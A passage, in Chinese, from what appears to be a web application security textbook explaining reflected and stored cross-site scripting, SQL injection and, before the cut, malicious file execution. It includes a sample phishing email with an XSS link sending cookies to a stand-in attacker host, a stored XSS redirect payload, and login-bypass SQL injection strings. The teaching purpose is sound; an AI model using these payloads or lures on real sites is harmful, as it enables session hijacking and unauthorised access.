

使用 JavaScript 构造 URL，即 XSS 攻击载荷，并将其发送给目标网站的合法用户。用户点击恶意链接后，攻击者的网站将获得攻击者想要访问的特定网站的会话凭据。这里有个重要点值得注意。特定 Web 服务器的 Cookie 只能用于向同一服务器/应用程序进行身份验证。因此，攻击者无法使用自己的攻击页面诱导个人提供会话详细信息。受害网站上的 XSS 漏洞被攻击者用作武器，以获取受害 Web 应用程序的会话凭据。另一个值得注意的点是，合法用户的浏览器会执行恶意 JavaScript，因为它认为该 JavaScript 来自合法应用程序。浏览器（表面上）没有违反“同源策略”，这就是为什么尽管脚本来自其他地方，它仍能访问由合法应用程序颁发的 Cookie。

网络钓鱼攻击完美体现了这种攻击类型。攻击者将包含 XSS 载荷的恶意 URL 发送给毫无戒心的用户。PayPal 和 eBay 等热门网站也曾成为基于网络钓鱼的 XSS 攻击的受害者。攻击者向用户发送一封电子邮件，内容大致如下：

发件人: customer.care@legit-web-application.com
收件人: unsuspecting.user@mailsite.com
主题: 账户维护活动
尊敬的用户
legit-web-application 所有用户的应用程序维护活动已安排在 2009 年 9 月 21 日至 23 日之间。下次您登录帐户时，请单击以下链接以激活您帐户的维护活动。
https://www.legit-web-application.com/app/errorPage.jsp?infoMessage=%3Cscript%3Evar+img=new+Image();img.src=%3Dhttp://www.i-am-attacker.com/foo?uid=12%26document.cookie%3C/script%3E
请执行此活动以避免服务中断
此致
客户关怀团队 – Legit-Web-Application。

用户根据这封电子邮件不会怀疑有任何诡诈行为。首先，电子邮件中提到的网站是合法 Web 应用程序的域名。用户不明白攻击者已在合法 Web 应用程序中发现了 XSS 漏洞。此外，由于存在 https（意味着连接已加密），用户产生了一种虚假的安全感。全球 PayPal 和 eBay 等多个热门网站都曾遭受网络钓鱼攻击，其网站上的 XSS 漏洞被用于实施会话劫持攻击，用户会信任来自这些网站的电子邮件并点击链接，从而导致其会话凭据被传输给攻击者。

正如上述示例所示，反射型 XSS 是应用程序价值的产物。信息类网站上的反射型 XSS 可能不如互联网银行网站上的反射型 XSS 漏洞危险或意图恶劣。在互联网银行网站上，会话凭据落入攻击者手中可能会造成灾难性后果，资金可能被转移，客户身份可能被盗用。

## 5.4.2.1.2 持久型 XSS

持久型 XSS（也称为存储型 XSS）是一种 XSS 类型，其中一个用户输入的恶意 JavaScript 存储在应用程序的数据库中，然后以未经任何清理或填充的方式显示给应用程序的其他用户。存储型 XSS 是跨站点脚本漏洞中最危险的类型。存储型 XSS 也被称为持久型 XSS。它在允许最终用户交互的网站上非常常见。例如，在公共论坛中，特定用户留下的消息可能会被论坛中的其他用户看到。其他用户可能会回复论坛中特定用户输入的问题。如果特定用户在消息中嵌入恶意 JavaScript 留下问题，而另一个毫无戒心的用户查看恶意用户发布问题的页面，那么代码将执行，该毫无戒心用户的会话凭据可能会被盗取。

存储型 XSS 也可用于更具破坏性的攻击。攻击者可能会发布 JavaScript，悄悄地将用户重定向到恶意网站，向用户投放恶意软件。XSS 蠕虫通过这种方法传播，用户会因为某个页面上的 XSS 漏洞而被恶意重定向到另一个网站，而该网站会向用户上传恶意软件。

让我们考虑一个存储型 XSS 攻击的简单示例。攻击者登录到合法的互联网论坛网站并输入以下问题：

```
Name: iAmA@TaCkEr
Subject: Microsoft Word File and Java
Please tell me how to read a Microsoft Word file using Java. I am using
Apache POI Libraries, but I am not able to understand. Is there a simpler
way to read Microsoft Word files using Java.
<p onmouseover='document.write("<META HTTP-EQUIV='refresh' content='0', url=http://www.i-am-attacker.com">')">Some of my code snippets are
available for view </p>
```

由于发布了上述消息，如果毫无戒心的用户打开包含此向量的页面并将鼠标悬停在消息上，则用户将被重定向到攻击者的网站。

存储型 XSS 极其危险，因为攻击者可以将恶意 JavaScript 存储在 <div>、<p> 和 <iframe> 等 HTML 元素中。

## 5.4.2.2 SQL 注入

企业 Web 应用程序通常连接到数据库以存储和检索信息。结构化查询语言（SQL）是关系型数据库的查询语言，使用它可以查询和/或操作数据库中的数据。Web 应用程序能够构建多个 SQL 查询，这些应用程序会根据用户要求即时构建 SQL 查询以执行适当的数据库操作。如果这些语句以不安全的方式构建，可能会导致一系列安全问题。SQL 注入是最危险的 Web 应用程序漏洞之一。SQL 注入甚至可能导致攻击者完全控制数据库服务器。尽管与跨站点脚本相比，Web 应用程序中的 SQL 注入漏洞更难发现，但这是一个危害巨大的攻击，其造成的损害比大多数其他 Web 应用程序攻击更为广泛。

让我们考虑一个基本 SQL 注入攻击的示例。Web 应用程序允许用户输入用户名，并从用户数据库中查询用户详细信息。该查询可能会这样写：

```
SELECT * from USERS where user_name='myValue';
```

现在假设用户以如下方式操纵此查询。用户不输入值 "myValue"，而是输入：myName' OR 1=1 --

```
SELECT * from USERS where user_name='myName' OR 1=1';
```

如果应用程序不验证数据库输入，将导致整个用户表显示给攻击者。上述攻击非常简单；1=1 条件是一个布尔值，始终为真，因此当条件为用户名 myName 或 1=1（始终为 TRUE 的条件）时，SELECT * from users 查询将显示整个数据库表。

SQL 注入比上面给出的示例强大得多。它可以用于绕过应用程序登录。让我们通过一个示例来探讨这一点：

```
SELECT * FROM users WHERE username='admin' and password='foo';
```

多个 Web 应用程序包含基于表单的身份验证，其中数据库用于存储用户信息。上述查询会遍历整个 users 表，直到找到用户名 'admin' 和密码 'foo'。当应用程序找到上述信息时，它会将用户验证到系统中并为用户创建新会话。现在，让我们探讨如何使用 SQL 注入攻击绕过此登录过程。如果攻击者知道用户名但不知道密码，此攻击特别有用：

```
admin'--
```

查询现在构建如下：

```
SELECT * FROM users WHERE username='admin'--' AND password= 'foo';
```

此查询基本上意味着以下内容：

```
SELECT * FROM users where username='admin'
```

注释符号将 SQL 查询构建为仅需要用户名即可将攻击者验证到应用程序中的查询。

SQL 注入攻击如今已演变为复杂的恶意软件，攻击者可以在输入字段中输入任意 SQL 查询，并实际控制数据库服务器，从而利用数据库平台和版本中固有的缓冲区溢出漏洞或命令执行漏洞。这些 SQL 注入蠕虫实际上可能导致攻击者完全控制服务器。事实上，SQL 注入恶意软件是 2008 年底 Heartland Payment Systems 安全漏洞的主要原因，该漏洞被誉为有史以来最大的数据泄露事件之一。

## 5.4.2.3 恶意文件执行

恶意文件执行不像跨站点脚本和 SQL 注入那样普遍的 Web 应用程序漏洞，但其影响可能比 XSS 或 SQL 注入致命数倍。这种 Web 应用程序漏洞与 Web 应用程序处理基于流或文件的输入的方式有关。某些 Web 应用程序直接信任用户输入的基于文件或流的

- 有关 Heartland Payment Systems 泄露事件的详细信息：http://voices.washingtonpost.com/securityfix/2009/01/payment_processor_breach_may_b.html

